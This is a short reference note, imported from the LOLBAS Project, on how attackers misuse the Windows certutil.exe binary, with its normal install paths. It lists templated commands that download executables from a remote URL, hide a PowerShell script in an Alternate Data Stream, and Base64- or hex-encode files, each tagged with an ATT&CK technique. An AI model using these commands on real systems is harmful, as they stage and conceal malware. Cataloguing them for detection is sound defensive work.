---
title: "Certutil.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, decode, download, encode]
---
# Certutil.exe

Windows binary used for handling certificates

## How attackers use it
- **Download** (T1105): Download and save an executable to disk in the current folder.
  `certutil.exe -urlcache -f {REMOTEURL:.exe} {PATH:.exe}`
- **Download** (T1105): Download and save an executable to disk in the current folder when a file path is specified, or `%LOCALAPPDATA%low\Microsoft\CryptnetUrlCache\Content\<hash>` when not.
  `certutil.exe -verifyctl -f {REMOTEURL:.exe} {PATH:.exe}`
- **ADS** (T1564.004): Download and save a .ps1 file to an Alternate Data Stream (ADS).
  `certutil.exe -urlcache -f {REMOTEURL:.ps1} {PATH_ABSOLUTE}:ttt`
- **Download** (T1105): Download and save an executable to `%LOCALAPPDATA%low\Microsoft\CryptnetUrlCache\Content\<hash>`.
  `certutil.exe -URL {REMOTEURL:.exe}`
- **Encode** (T1027.013): Command to encode a file using Base64
  `certutil -encode {PATH} {PATH:.base64}`
- **Decode** (T1140): Command to decode a Base64 encoded file.
  `certutil -decode {PATH:.base64} {PATH}`
- **Decode** (T1140): Command to decode a hexadecimal-encoded file.
  `certutil -decodehex {PATH:.hex} {PATH}`

## Normal locations
- `C:\Windows\System32\certutil.exe`
- `C:\Windows\SysWOW64\certutil.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
